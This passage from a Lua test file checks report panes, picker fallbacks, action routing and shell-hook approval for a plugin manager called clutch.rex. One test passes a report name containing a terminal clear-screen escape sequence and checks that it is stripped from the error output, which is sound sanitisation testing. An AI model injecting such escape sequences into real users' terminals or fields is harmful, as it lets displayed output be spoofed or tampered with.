  e = env(typing({ [1] = { "x" } }))
  e.invoke = answering(nil, 'the configuration file defines no action "clutch_health"')
  assert_eq(Report.main({ report = "health", pane = true, keys = true }, e), 1)
  assert_eq(
    screen(e),
    'Plugins: Health Check\n\n  FAILED     the configuration file\n             defines no action\n             "clutch_health"\n\n✗ Could not make the report\nPress any key to close'
  )

  -- A report that doesn't exist.
  e = env()
  e.invoke = answering({})
  asked = {}
  assert_eq(Report.main({ report = "nope\27[2J" }, e), 2)
  assert_eq(e.text(), "clutch.rex: no report nope[2J (reports: status, health, verify, profile, log, clean, shell)\n")
  assert_eq(Report.main({}, e), 2)
  assert_eq(#asked, 0)
end)

T.test("script: cmd=report shows the named report", function()
  setup("script")
  local e = env(typing({ [1] = { "x" } }))
  local asked
  e.invoke = function(name, args)
    asked = { name = name, args = args }
    return { beta = { { short = "abc1234", date = "2026-12-10", author = "A", subject = "s" } } }
  end
  local out = {}
  local function put(s)
    out[#out + 1] = s
  end
  local args = { cmd = "report", report = "log", plugin = "beta", limit = 2, pane = true, keys = true }
  assert_eq(Script.main(args, { print = put, report = e }), 0)
  assert_eq(asked.name, "clutch_log")
  assert_eq(asked.args.plugin, "beta")
  assert_eq(asked.args.limit, 2)
  assert_eq(screen(e), "Plugins: Log · beta\n\n  abc1234    2026-12-10  s (A)\n\nPress any key to close")
  assert_eq(#out, 0)

  assert_eq(Script.main({ cmd = "report", report = "nope" }, { print = put, report = env() }), 2)
  assert_true(Script.USAGE:find("report=status", 1, true), "usage lists the reports")
  for _, name in ipairs(Report.NAMES) do
    assert_true(Script.USAGE:find("[ =]" .. name .. "[ ,]"), "usage names the " .. name .. " report")
  end
end)

--- Run `fn` with a `rex` whose `session.new_layer` is `new_layer`, whose `ui.pick` records what
--- it is asked in `picks`, whose `action` records each definition in `actions`, and whose CLI
--- is `/bin/rex`.
local function with_rex(new_layer, fn)
  local had = type(rex) == "table"
  if not had then
    ---@diagnostic disable-next-line: missing-fields -- a bare stand-in; the test fills in what is used
    _G.rex = {}
  end
  local saved =
    { session = rex.session, layout = rex.layout, ui = rex.ui, action = rex.action, find = Process.find_rex_cli }
  local picks, actions = {}, {}
  rex.session = { new_layer = new_layer }
  rex.layout = {
    block = function(b)
      return { block = b }
    end,
  }
  rex.ui = {
    pick = function(p)
      for _, item in ipairs(p.items) do
        if item.id == "local" then
          return item.id
        end
      end
      picks[#picks + 1] = p
      return nil, "cancelled"
    end,
  }
  -- Recording the definitions instead of registering them.
  ---@diagnostic disable-next-line: duplicate-set-field
  rex.action = function(def)
    actions[def.name] = def
  end
  Process.find_rex_cli = function()
    return "/bin/rex"
  end
  local ok, err = pcall(fn, picks, actions)
  rex.session, rex.layout, rex.ui, rex.action = saved.session, saved.layout, saved.ui, saved.action
  Process.find_rex_cli = saved.find
  if not had then
    _G.rex = nil
  end
  if not ok then
    error(err, 0)
  end
end

local function named_report(line, report, name, limit)
  local request = assert(Util.json_decode(assert(line:match(" %-%-args (.+)$"), line)))
  assert_eq(request.cmd, "report")
  assert_eq(request.pane, true)
  assert_eq(request.report, report)
  assert_eq(request.plugin, name)
  assert_eq(request.limit, limit)
  return request
end

T.test("ui: a report opens the report viewer in a floating pane", function()
  setup("ui")
  local calls = {}
  with_rex(function(args)
    calls[#calls + 1] = args
    return { layer_id = "layer:1", block_ids = { "block:1" }, revision = 2 }
  end, function(picks)
    assert_eq(UI.open_report("log", { plugin = "beta", limit = 7 }), true)
    local a = calls[1]
    assert_eq(table.concat(a.bounds, ","), "0.15,0.15,0.7,0.7")
    assert_eq(a.focus, true)
    assert_eq(a.layout.block.options.shell, "none")
    local command = a.layout.block.options.command
    if Platform.windows then
      assert_eq(command[1], "/bin/rex")
    else
      assert_eq(command[1] .. " " .. command[2], "/bin/sh -c")
      assert_eq(command[3], Pane.SH)
    end
    local line = table.concat(command, " ", Platform.windows and 1 or 5)
    has(line, "/bin/rex --autostart=false ")
    has(line, " do " .. Job.script_path() .. " --args ")
    local request = named_report(line, "log", "beta", 7)
    assert_eq(Util.is_list(request.checkouts), Platform.windows)

    -- Every report: the pane, and nothing computed or asked here.
    local saved = { Manage.health, Manage.verify, Manage.profile, Manage.log, Manage.clean, Manage.status }
    local function never()
      error("the action made the report itself", 0)
    end
    Manage.health, Manage.verify, Manage.profile, Manage.log, Manage.clean = never, never, never, never, never
    Manage.status = never
    local ok, err = pcall(function()
      for i, name in ipairs(Report.NAMES) do
        UI.report(name)
        local shown = table.concat(calls[#calls].layout.block.options.command, " ")
        assert_eq(#calls, 1 + i)
        assert_eq(shown:match(" pane=true report=(%S+)$"), name)
        lacks(shown, "plugin=")
      end
      -- One plugin's status: the same report, with its name.
      UI.report("status", { plugin = "beta" })
      named_report(table.concat(calls[#calls].layout.block.options.command, " "), "status", "beta")
      -- One plugin's shell hooks, to read.
      UI.report("shell", { plugin = "null" })
      named_report(table.concat(calls[#calls].layout.block.options.command, " "), "shell", "null")
    end)
    Manage.health, Manage.verify, Manage.profile, Manage.log, Manage.clean =
      saved[1], saved[2], saved[3], saved[4], saved[5]
    Manage.status = saved[6]
    assert_true(ok, err)
    assert_eq(#picks, 0)
  end)
end)

T.test("ui: without a pane the reports are pickers", function()
  setup("ui_off", { ui = { pane = false } })
  with_rex(function()
    error("no pane was asked for", 0)
  end, function(picks)
    local opened, err = UI.open_report("health")
    assert_eq(opened, false)
    assert_eq(err, "ui.pane is off")
    UI.report("health")
    assert_eq(picks[1].title, "Plugins: Health")
    UI.report("verify")
    assert_eq(picks[2].title, "Plugins: Verify Integrity")
    UI.report("profile")
    assert_eq(picks[3].title, "Plugins: Startup Profile")
    UI.report("clean")
    assert_eq(picks[4].title, "Plugins: Clean")
    UI.report("log")
    assert_eq(picks[5].title, "Plugins: Recent Commits")
    UI.report("log", { plugin = "nope" })
    assert_eq(picks[6].title, "Log: nope")
    -- Status: the plugins to choose from, each with its state; one plugin's status: its facts.
    UI.report("status")
    assert_true(picks[7].title:find("^Plugins %(%d+%)$"), picks[7].title)
    assert_eq(picks[7].placeholder, "Select a plugin to inspect or manage")
    local me = picks[7].items[#picks[7].items]
    assert_eq(me.title, "clutch.rex")
    assert_true(me.subtitle:find("^loaded"), me.subtitle)
    UI.report("status", { plugin = "clutch.rex" })
    assert_eq(picks[8].title, "Plugin: clutch.rex")
    local facts = {}
    for _, item in ipairs(picks[8].items) do
      facts[#facts + 1] = item.title
    end
    has(table.concat(facts, ", "), "Status, Directory")
    UI.report("status", { plugin = "nope" })
    assert_eq(picks[9].items[1].title, "No plugin named nope")
    assert_eq(#picks, 9)

    -- The list says the same as the table about a held-back plugin: it isn't healthy while
    -- the running config holds it back, and one that loaded first isn't "not loaded".
    local saved = Manage.status
    Manage.status = function()
      return {
        plugins = {
          plugin("a", { lazy = true, held_back = true }),
          plugin("b", { loaded = true, held_back = true, incomplete = "x", checkout_incomplete = true }),
          plugin("c", { held_back = true, needs_build = "the build has not run yet" }),
          plugin("d", { loaded = true, held_back = true, full_commit = ("a"):rep(40), runtime_commit = ("b"):rep(40) }),
        },
        disabled = {},
        to_clean = {},
      }
    end
    local ok, why = pcall(UI.report, "status")
    Manage.status = saved
    assert_true(ok, why)
    local rows = picks[10].items
    assert_eq(rows[1].subtitle, "held back until the config reloads, not loaded")
    assert_eq(rows[2].subtitle, "checkout stopped partway, reads no more modules")
    assert_eq(rows[3].subtitle, "needs build, not loaded")
    has(rows[4].subtitle, "reads no more modules")
    has(rows[4].subtitle, "check reload")

    -- Shell hooks: the line each shell needs; one plugin's hooks: its files (not their text).
    UI.report("shell")
    assert_eq(picks[11].title, "Shell Hook Loader Snippets")
    assert_eq(#picks[11].items, 4)
    assert_eq(picks[11].items[4].title, "PowerShell ($PROFILE)")
    assert_eq(picks[11].items[4].subtitle, require("clutch.manage.shell").snippet("powershell"))
    assert_true(picks[11].items[1].subtitle:find("init.zsh", 1, true), picks[11].items[1].subtitle)
    UI.report("shell", { plugin = "nope" })
    assert_eq(picks[12].title, "Shell Hooks: nope")
    assert_eq(picks[12].items[1].title, "nope has no shell hooks")
    saved = Manage.shell_status
    Manage.shell_status = function(opts)
      assert_eq(opts.plugins, "x")
      return {
        plugins = {
          {
            name = "x",
            shells = {
              zsh = { { rel = "shell/zsh/a.zsh", path = "/p/a.zsh", state = "pending", sha256 = ("ab"):rep(32) } },
            },
          },
        },
      }
    end
    ok, why = pcall(UI.report, "shell", { plugin = "x" })
    Manage.shell_status = saved
    assert_true(ok, why)
    assert_eq(picks[13].items[1].title, "[zsh] shell/zsh/a.zsh — pending")
    assert_eq(picks[13].items[1].subtitle, "/p/a.zsh · sha256:abababababab")
  end)

  -- A pane that fails to open falls back the same way.
  setup("ui_fails")
  with_rex(function()
    return nil, "no window"
  end, function(picks)
    UI.report("health")
    assert_eq(picks[1].title, "Plugins: Health")
  end)
end)

T.test("ui: without a desktop client the local report falls back to a labeled picker", function()
  -- There the pane would open on the other server's machine, where neither the viewer's
  -- command nor this server's actions are; and asking for it would wait on the client.
  setup("ui_remote")
  local remote = { origin = "palette", server = "windows" }
  local prefix = require("clutch.core.platform").windows and "This PC · " or "This Mac · "
  local asked = 0
  with_rex(function()
    error("a pane was asked for", 0)
  end, function(picks)
    local saved = rex.call
    -- Counting the questions instead of asking a server.
    ---@diagnostic disable-next-line: duplicate-set-field
    rex.call = function()
      asked = asked + 1
      return nil, "no server in this test"
    end
    local ok, err = pcall(function()
      local opened, why = UI.open_report("health", nil, remote)
      assert_eq(opened, false)
      assert_eq(why, "the desktop viewer is unavailable")
      opened, why = UI.open_run("1-1-1", remote)
      assert_eq(opened, false)
      assert_eq(why, "the desktop viewer is unavailable")
      assert_eq(asked, 0, "and no server was asked for its address")

      UI.report("health", nil, remote)
      assert_eq(picks[1].title, prefix .. "Plugins: Health")
      UI.report("log", { plugin = "nope" }, remote)
      assert_eq(picks[2].title, prefix .. "Log: nope")
      UI.show_started("Plugins: Sync", { started = true, id = "1-1-1", log = "/x/output.log" }, remote)
      assert_eq(picks[3].items[1].title, "Started in the background")
      UI.show_job(remote)
      assert_eq(picks[4].title, prefix .. "Plugins: Last Background Run")
      UI.report("status", nil, remote)
      assert_true(picks[5].title:find("^" .. prefix .. "Plugins %("), picks[5].title)
      UI.report("status", { plugin = "clutch.rex" }, remote)
      assert_eq(picks[6].title, prefix .. "Plugin: clutch.rex")
      UI.report("shell", nil, remote)
      assert_eq(picks[7].title, prefix .. "Shell Hook Loader Snippets")
      UI.report("shell", { plugin = "nope" }, remote)
      assert_eq(picks[8].title, prefix .. "Shell Hooks: nope")

      -- The viewer's command is given this server's address the way a background run is: asked
      -- of the server for a session here, never for a session elsewhere.
      asked = 0
      assert_true(Job.viewer_argv("report", { report = "health" }, { origin = "palette" }))
      assert_eq(asked, 1)
      assert_true(Job.viewer_argv("report", { report = "health" }, remote))
      assert_true(Job.watch_argv("1-1-1", { pane = true }, remote))
      assert_eq(asked, 1, "a session on another server: its server is not asked")
    end)
    rex.call = saved
    assert_true(ok, err)
  end)
end)

T.test("ui: the hub and a plugin's picker choose; what there is to read opens in the pane", function()
  setup("ui_choose")
  local calls = {}
  with_rex(function(args)
    calls[#calls + 1] = table.concat(args.layout.block.options.command, " ")
    return { layer_id = "layer:1" }
  end, function(picks)
    -- Answer the pickers in turn.
    local answers = {}
    rex.ui.pick = function(p)
      picks[#picks + 1] = p
      local answer = table.remove(answers, 1)
      if answer == nil then
        return nil, "cancelled"
      end
      return answer
    end
    local function ids(p)
      local out = {}
      for _, item in ipairs(p.items) do
        out[#out + 1] = item.id
      end
      return table.concat(out, " ")
    end
    local ctx = { origin = "palette" }

    -- Plugins: Manage… > Status: the table, in the pane.
    answers = { "status" }
    UI.show_home(ctx)
    assert_eq(#picks, 1)
    assert_eq(ids(picks[1]):match("^status plugin job sync "), "status plugin job sync ")
    assert_eq(#calls, 1)
    has(calls[1], " pane=true report=status")
    lacks(calls[1], "plugin=")

    -- Plugins: Manage… > Manage a Plugin… > clutch.rex > Details: its status, in the pane.
    answers = { "plugin", "plugin:clutch.rex", "details" }
    UI.show_home(ctx)
    assert_eq(#picks, 4)
    assert_eq(picks[3].placeholder, "Select a plugin to inspect or manage")
    assert_eq(picks[4].title, "Plugin: clutch.rex")
    local detail = picks[4].items[1]
    assert_eq(detail.id .. " " .. detail.title, "details Details")
    assert_true(detail.subtitle:find("^loaded"), "Details says the plugin's state: " .. tostring(detail.subtitle))
    -- Nothing to read is left in the picker: every row is something to choose.
    for _, item in ipairs(picks[4].items) do
      assert_true(not item.id:find("^info:"), item.id)
    end
    assert_eq(#calls, 2)
    named_report(calls[2], "status", "clutch.rex")

    -- Plugins: Shell Hooks: the overview and a plugin's hooks open in the pane; approving and
    -- revoking stay choices.
    local saved = { Manage.shell_status, Manage.shell_approve, Manage.shell_revoke }
    local did = {}
    Manage.shell_status = function()
      local st = hooks_status()
      st.plugins[3].pending = { "bash" }
      st.plugins[3].shells.powershell = { { rel = "shell/powershell/init.ps1", state = "pending" } }
      st.snippets.powershell = ". 'D:/My Plugins/shell/init.ps1'"
      return st
    end
    Manage.shell_approve = function(name)
      did[#did + 1] = "approve " .. name
      return true
    end
    Manage.shell_revoke = function(name)
      did[#did + 1] = "revoke " .. name
      return false, "another clutch.rex operation is running"
    end
    local ok, err = pcall(function()
      answers = { "shell", "overview" }
      UI.show_home(ctx)
      assert_eq(#picks, 6)
      assert_eq(picks[6].title, "Plugins: Shell Hooks")
      assert_eq(ids(picks[6]), "overview plugin:off plugin:prompt plugin:sneaky plugin:trusted")
      assert_eq(picks[6].items[4].detail, "needs approval")
      assert_eq(picks[6].items[2].detail, nil)
      assert_eq(#calls, 3)
      has(calls[3], " pane=true report=shell")
      lacks(calls[3], "plugin=")

      answers = { "plugin:sneaky", "review" }
      UI.show_shell(ctx)
      assert_eq(#picks, 8)
      assert_eq(picks[8].title, "Shell Hooks: sneaky")
      assert_eq(ids(picks[8]), "review approve revoke", "reading comes first")
      assert_eq(#calls, 4)
      named_report(calls[4], "shell", "sneaky")
      assert_eq(#did, 0)

      answers = { "plugin:sneaky", "approve", "setup:powershell" }
      UI.show_shell(ctx)
      assert_eq(did[1], "approve sneaky")
      assert_eq(picks[11].title, "Approved shell hooks: sneaky")
      assert_eq(ids(picks[11]), "overview setup:bash setup:powershell")
      has(picks[11].items[3].title, "$PROFILE")
      assert_eq(picks[11].items[3].subtitle, ". 'D:/My Plugins/shell/init.ps1'")
      has(calls[5], " pane=true report=shell")
      lacks(calls[5], "plugin=")
      answers = { "plugin:sneaky", "revoke" }
      UI.show_shell(ctx)
      assert_eq(did[2], "revoke sneaky")
      assert_eq(picks[14].items[1].title, "Not revoked")
      assert_eq(picks[14].items[1].subtitle, "another clutch.rex operation is running")
      assert_eq(#calls, 5, "revoking opens no pane")

      -- A refused approval, and one that was saved while the loaders don't source the hooks.
      local approve = Manage.shell_approve
      for title, saved_too in pairs({ ["Not approved"] = false, ["Approved, with problems"] = true }) do
        Manage.shell_approve = function()
          return false, "why", saved_too or nil
        end
        local before = #picks
        answers = { "plugin:sneaky", "approve" }
        UI.show_shell(ctx)
        assert_eq(picks[#picks].items[1].title, title)
        assert_eq(picks[#picks].items[1].subtitle, "why")
        local extra = #picks - before
        for _ = 1, extra do
          table.remove(picks)
        end
      end
      Manage.shell_approve = approve

      -- No plugin ships hooks: there is nothing to choose, so the overview opens at once.
      Manage.shell_status = function()
        return { loader_dir = "/data/shell", snippets = {}, plugins = {} }
      end
      UI.show_shell(ctx)
      assert_eq(#picks, 14, "no picker")
      assert_eq(#calls, 6)
      has(calls[6], " pane=true report=shell")
      lacks(calls[6], "plugin=")

      -- Every icon in these pickers is one Rex has.
      local known = {}
      for _, icon in ipairs({ "document", "folder", "branch", "terminal", "code", "server", "database", "package" }) do
        known[icon] = true
      end
      for _, icon in ipairs({ "globe", "link", "person", "tag", "clock", "star", "gear", "plus" }) do
        known[icon] = true
      end
      for i = 1, #picks do
        for _, item in ipairs(picks[i].items) do
          assert_true(known[item.icon], "icon " .. tostring(item.icon) .. " of " .. item.title)
        end
      end
    end)
    Manage.shell_status, Manage.shell_approve, Manage.shell_revoke = saved[1], saved[2], saved[3]
    assert_true(ok, err)
  end)
end)

T.test("Log: the pane can read selected repositories itself while the API still returns commits", function()
  local repo = T.make_repo("history", "history")
  repo.commit("second", "new\n")
  local opts = T.options(Util.join(T.tmp, "log-pane"))
  clutch.setup({ { name = "history", dir = repo.work, lazy = true } }, opts)
  Config.options.actions = { enabled = true }
  with_rex(function()
    error("the viewer's request opened another pane")
  end, function(_, actions)
    Actions.register()
    local function invoke(name, args)
      return actions[name].run({ origin = "api" }, args)
    end
    local logs = invoke("clutch_log", { plugin = "history", limit = 2 })
    assert_eq(#logs.history, 2)
    assert_eq(logs.history[1].subject, "change second")
    assert_eq(#Manage.log_repos({ plugins = "missing" }), 0)
    local e = env(typing({ [1] = { "x" } }))
    e.columns = 100
    e.invoke = function()
      error("the viewer already has the checkouts")
    end
    local argv = Job.script_argv("/bin/rex", "report", {
      report = "log",
      plugin = "history",
      limit = 1,
      pane = true,
      keys = true,
      checkouts = Manage.log_repos({ plugins = "history" }),
    })
    assert_eq(argv[#argv - 1], "--args")
    local args = assert(Util.json_decode(argv[#argv]))
    assert_eq(#args.checkouts, 1)
    assert_eq(args.checkouts[1].dir, repo.work)
    assert_eq(Script.main(args, { report = e }), 0)
    has(screen(e), logs.history[1].short)
    lacks(screen(e), logs.history[2].short)
  end)
end)

if Platform.windows and type(rex) == "table" then
  T.test("Log: Rex decodes the Windows pane command with one checkout or none", function()
    local repo = T.make_repo("with space", "history")
    local opts = T.options(Util.join(T.tmp, "log-command"))
    clutch.setup({ { name = "history", dir = repo.work, lazy = true } }, opts)
    local cli = assert(Process.find_rex_cli())
    local function run(name)
      local argv
      with_rex(function(args)
        argv = args.layout.block.options.command
        return { layer_id = "layer:1" }
      end, function()
        assert_true(UI.open_report("log", { plugin = name }))
      end)
      assert(argv)
      argv[1] = cli
      local res = assert(Process.exec(argv, { stdin = "q\n", timeout = 10, env = { GIT_DIR = T.tmp } }))
      assert_true(res.ok, res.stderr .. res.stdout)
      return res.stdout
    end
    has(run("history"), repo.head():sub(1, 7))
    has(run("absent"), "No installed git plugins")
  end)
end

T.test("Log: malformed launch data fails and a missing checkout leaves the other results visible", function()
  local repo = T.make_repo("also", "also")
  local function show(checkouts, code)
    local e = env(typing({ [1] = { "q" } }))
    e.columns, e.rows = 100, 30
    assert_eq(Report.main({ report = "log", pane = true, keys = true, checkouts = checkouts }, e), code)
    return screen(e)
  end
  has(show({ history = {} }, 1), "Invalid checkout list")
  has(show({ { name = "bad", dir = "relative" } }, 1), "Invalid checkout")
  has(show({}, 0), "No installed git plugins")
  local shown = show({ { name = "also", dir = repo.work }, { name = "gone", dir = T.tmp } }, 1)
  has(shown, repo.head():sub(1, 7))
  has(shown, "checkout no longer available")
end)

T.test("Log: without a pane or without Git the viewer asks for commits as usual", function()
  local function check(pane)
    local e = env(typing({ [1] = { "q" } }))
    local called = false
    e.invoke = function(name, args)
      assert_eq(name, "clutch_log")
      assert_eq(args.limit, 5)
      assert_eq(args.checkouts, nil)
      called = true
      return {}
    end
    assert_eq(Report.main({ report = "log", pane = pane, keys = true, checkouts = {} }, e), 0)
    assert_true(called)
  end
  check(false)
  local find = Process.find_git
  Process.find_git = function()
    return nil
  end
  local ok, err = pcall(check, true)
  Process.find_git = find
  assert_true(ok, err)
end)

T.test("actions: from the palette a report opens the pane; asked by anything else it answers", function()
  setup("actions")
  Config.options.actions = { enabled = true }
  local calls = {}
  with_rex(function(args)
    calls[#calls + 1] = table.concat(args.layout.block.options.command, " ")
    return { layer_id = "layer:1" }
  end, function(picks, actions)
    Actions.register()
    local palette, api = { origin = "palette" }, { origin = "api" }
    local function opened(name, args, want)
      local before = #calls
      assert_eq(actions[name].run(palette, args), nil, name .. " returns nothing once the pane is open")
      assert_eq(#calls, before + 1, name .. " opened a pane")
      if args.plugin then
        named_report(calls[#calls], want, args.plugin, args.limit)
      else
        has(calls[#calls], want)
      end
    end
    opened("clutch_health", {}, " pane=true report=health")
    opened("clutch_verify", { plugin = "beta" }, "verify")
    opened("clutch_profile", {}, " pane=true report=profile")
    opened("clutch_log", { plugin = "1e3", limit = 3 }, "log")
    opened("clutch_log", {}, " report=log")
    opened("clutch_clean", { dry_run = true }, " report=clean")
    opened("clutch_status", {}, " pane=true report=status")
    assert_eq(#picks, 0)

    -- The report viewer's own question (`rex.invoke` from its pane) gets the data, and no pane.
    local before = #calls
    assert_eq(type(actions.clutch_health.run(api, {}).checks), "table")
    assert_eq(type(actions.clutch_verify.run(api, {}).verified), "table")
    assert_eq(type(actions.clutch_profile.run(api, {}).plugins), "table")
    assert_eq(type(actions.clutch_log.run(api, { limit = 1 })), "table")
    local dry = actions.clutch_clean.run(api, { dry_run = true })
    assert_eq(dry.dry_run, true)
    assert_eq(type(dry.removed), "table")
    assert_eq(type(actions.clutch_status.run(api, {}).plugins), "table")
    assert_eq(#calls, before, "no pane for a caller that isn't the palette or a key")
    assert_eq(#picks, 0)

    -- Each action passes its context on: from a session on another server, the picker answers.
    local remote = { origin = "palette", server = "windows" }
    local reports =
      { "clutch_health", "clutch_verify", "clutch_profile", "clutch_log", "clutch_clean", "clutch_status" }
    for i, name in ipairs(reports) do
      actions[name].run(remote, { dry_run = true })
      assert_eq(#picks, i, name .. " answered in a picker")
    end
    actions.clutch_job.run(remote, {})
    assert_eq(#picks, 7, "and so does Last Background Run")
    assert_eq(#calls, before)

    -- Shell Hooks is something to choose in: a picker for the palette, here and for a session
    -- elsewhere. Any other caller gets the states, or with action=review one plugin's hooks
    -- to read (what the report viewer asks from its pane).
    local shell_status = Manage.shell_status
    Manage.shell_status = hooks_status
    local chose, why_not = pcall(function()
      assert_eq(actions.clutch_shell.run(palette, {}), nil)
      assert_eq(#picks, 8)
      assert_eq(picks[8].title, "Plugins: Shell Hooks")
      actions.clutch_shell.run(remote, {})
      assert_eq(#picks, 9)
      assert_true(picks[9].title:find(" · Plugins: Shell Hooks$"))
    end)
    Manage.shell_status = shell_status
    assert_true(chose, why_not)
    assert_eq(#calls, before)
    -- No plugin here ships hooks, so there is nothing to choose: the palette gets the overview.
    assert_eq(actions.clutch_shell.run(palette, {}), nil)
    assert_eq(#picks, 9)
    assert_eq(#calls, before + 1)
    has(calls[#calls], " pane=true report=shell")
    before = #calls
    assert_eq(type(actions.clutch_shell.run(api, {}).plugins), "table")
    local review = actions.clutch_shell.run(api, { action = "review", plugin = "nope" })
    assert_eq(review.name, "nope")
    assert_eq(#review.hooks, 0)
    assert_eq(type(actions.clutch_shell.run(palette, { action = "review", plugin = "nope" }).hooks), "table")
    local ok, err = pcall(actions.clutch_shell.run, api, { action = "review" })
    assert_eq(ok, false)
    assert_eq(err, "action=review needs plugin=NAME")
    assert_eq(#picks, 9)
    assert_eq(#calls, before)

    -- Reload Rex Config: the palette hears of a failure in a picker; every caller gets the result.
    local saved = Manage.reload_config
    local reloaded = true
    Manage.reload_config = function()
      return reloaded and { reloaded = true } or { reloaded = false, error = "the server said no" }
    end
    local done, why = pcall(function()
      assert_eq(actions.clutch_reload.run(palette, {}).reloaded, true)
      assert_eq(#picks, 9, "nothing to say about a reload that worked")
      reloaded = false
      assert_eq(actions.clutch_reload.run(api, {}).error, "the server said no")
      assert_eq(#picks, 9, "no picker for a caller that isn't the palette or a key")
      assert_eq(actions.clutch_reload.run(palette, {}).reloaded, false)
      assert_eq(picks[10].title, "Reload Rex Config")
      assert_eq(picks[10].items[1].title, "Reload failed")
      assert_eq(picks[10].items[1].subtitle, "the server said no")
    end)
    Manage.reload_config = saved
    assert_true(done, why)
  end)
end)

T.test("ui: pickers use Rex's own icons, flag what needs attention, and hold nothing only to read", function()
  setup("ui_tidy")
  -- The 16 icon names Rex documents. Any other name gets no icon and a warning.
  local known = {}
  for _, icon in ipairs({ "document", "folder", "branch", "terminal", "code", "server", "database", "package" }) do
    known[icon] = true
  end
  for _, icon in ipairs({ "globe", "link", "person", "tag", "clock", "star", "gear", "plus" }) do
    known[icon] = true
  end
  -- Every icon name written in the code that builds pickers.
  for _, file in ipairs({ "ui.lua", "actions.lua" }) do
    local src = assert(Fs.read_file(Util.join(root_dir, "lua", "clutch", file)))
    for icon in src:gmatch('icon = "([^"]*)"') do
      assert_true(known[icon], file .. " uses the icon `" .. icon .. "`, which Rex doesn't have")
    end
  end

  -- `fine` and `lazy` have blocks, declared or not: the rows and flags below stay the same.
  local plugins = {
    plugin("fine", {
      loaded = true,
      full_commit = string.rep("a", 40),
      has_build = true,
      build = { ok = true },
      block = { name = "clutch.fine", program = "bin/fine", declared = true },
    }),
    plugin("lazy", {
      lazy = true,
      has_build = false,
      block = { name = "clutch.lazy", reason = "program `bin/lazy` is missing. Does it need a build?", problem = true },
    }),
    plugin("missing", { installed = false }),
    plugin("unbuilt", { has_build = true, needs_build = "the build has not run yet", build = { error = "exit 2" } }),
    plugin("partial", { incomplete = "x", checkout_incomplete = true, held_back = true }),
    plugin("held", {
      held_back = true,
      dependencies = { "fine" },
      dependency_hold = "first request",
      dependency_notes = { "second request" },
    }),
    plugin("bad", { error = "boom" }),
    plugin("dangling", { installed = false, broken = "points nowhere" }),
    plugin("here", { local_plugin = true, loaded = true, has_build = true }),
    plugin("clutch.rex", { me = true, managed = false, skip_reason = "its checkout is a symlink", loaded = true }),
  }
  local saved = { Manage.status, Manage.log, Job.last }
  Manage.status = function()
    return {
      root = "/p",
      setup_ms = 1.5,
      plugins = plugins,
      disabled = { "off" },
      to_clean = { { name = "stale", dir = "/p/stale" } },
    }
  end
  Manage.log = function()
    return { fine = { { short = "abc1234", subject = "fix", author = "A", date = "2026-01-01" } } }
  end
  with_rex(function()
    return nil, "no window"
  end, function(picks)
    local function ids(p)
      local out = {}
      for _, item in ipairs(p.items) do
        out[#out + 1] = item.id
      end
      return table.concat(out, " ")
    end
    local ok, err = pcall(function()
      -- Manage a Plugin…: the plugins there are to choose, and nothing else. One that needs
      -- attention says so at the far end of its row.
      UI.show_plugins()
      assert_eq(#picks[1].items, #plugins, "no rows for disabled plugins or unused directories")
      local flags = {}
      for _, row in ipairs(picks[1].items) do
        assert_eq(row.icon, "package")
        flags[#flags + 1] = row.title .. "=" .. tostring(row.detail)
      end
      assert_eq(
        table.concat(flags, " "),
        "fine=nil lazy=nil missing=not installed unbuilt=needs build partial=incomplete held=held back"
          .. " bad=error dangling=broken here=nil clutch.rex=nil"
      )
      -- Status without the pane is the same list with what Status also reports.
      UI.report("status")
      assert_eq(#picks[2].items, #plugins + 2)
      assert_eq(ids(picks[2]):match("disabled:off clean:stale$"), "disabled:off clean:stale")

      -- A plugin's picker: only what can be done with it. That clutch.rex doesn't update
      -- itself is said on Details, which has the reason.
      UI.show_plugin_detail(plugins[10])
      assert_eq(ids(picks[3]), "details log")
      assert_eq(picks[3].items[1].detail, "doesn't update itself")
      UI.show_plugin_detail(plugins[1])
      assert_eq(ids(picks[4]), "details preview update log restore build")
      assert_eq(picks[4].items[6].title, "Rebuild fine")
      assert_eq(picks[4].items[2].title, "Preview Update")
      assert_true(picks[4].items[2].subtitle:find("run log", 1, true))
      assert_eq(picks[4].items[1].detail, nil)
      UI.show_plugin_detail(plugins[3])
      assert_eq(ids(picks[5]), "details install")
      UI.show_plugin_detail(plugins[9])
      assert_eq(ids(picks[6]), "details build")
      plugins[10].managed = true
      UI.show_plugin_detail(plugins[10])
      assert_eq(ids(picks[7]), "details self-update restore log")
      assert_eq(picks[7].items[1].detail, nil)
      plugins[10].managed = false
      UI.show_plugin_detail(plugin("pinned", { pin = true, has_build = false, full_commit = plugins[1].full_commit }))
      assert_eq(ids(picks[8]), "details update log restore")
      UI.show_plugin_detail(plugins[2])
      assert_eq(ids(picks[9]), "details update log restore", "no Git commit to preview and no build")
      UI.show_plugin_detail(plugins[4])
      assert_eq(picks[10].items[#picks[10].items].title, "Build unbuilt")
      UI.show_plugin_detail(plugin("waiting", { revision = true, revision_hold = "Review", has_build = true }))
      assert_eq(ids(picks[11]), "details revision update log restore", "cannot build a held revision")
      UI.show_plugin_detail(plugin("older-host"))
      assert_eq(ids(picks[12]), "details update log restore build", "older hosts omit has_build")

      -- Every other picker, for its icons: the hub, and what the reports and results are
      -- when the pane can't open.
      ---@type table?
      local last = nil
      -- One stand-in, so the annotation for the stub is needed once.
      ---@diagnostic disable-next-line: duplicate-set-field -- the latest run is whatever the test says
      Job.last = function()
        return last
      end
      UI.show_home()
      UI.show_job()
      last = {
        id = "1-1-1",
        cmd = "sync",
        state = "finished",
        ok = false,
        changed = true,
        reload = true,
        reloaded = false,
        reload_warnings = { "w" },
        summary = "  updated    a\n  shell      a: hooks changed",
        log = "/x/output.log",
      }
      UI.show_job()
      last = { id = "1-1-2", cmd = "sync", state = "running", exited = true, exit_code = 1 }
      UI.show_job()
      last = { id = "1-1-3", cmd = "sync", state = "started", unconfirmed = true }
      UI.show_job()
      for _, name in ipairs({ "unbuilt", "held", "bad", "dangling", "clutch.rex", "nope" }) do
        UI.show_plugin_info(name)
        if name == "held" then
          local rows = picks[#picks].items
          assert_eq(rows[#rows - 1].subtitle, "first request")
          assert_eq(rows[#rows].subtitle, "second request")
        end
      end
      UI.show_health({ checks = { { level = "ok", label = "git", detail = "2.4" }, { level = "error", label = "x" } } })
      UI.show_verify({
        issues = { { name = "a", problems = { "x" } } },
        verified = { { name = "b", commit = "abc" } },
        skipped = { { name = "c", reason = "local" } },
      })
      UI.show_verify({})
      UI.show_profile({ setup_ms = 1, plugins = { { name = "a", time_ms = 1 } } })
      assert_eq(picks[#picks].items[1].subtitle, "1 loaded plugin(s)")
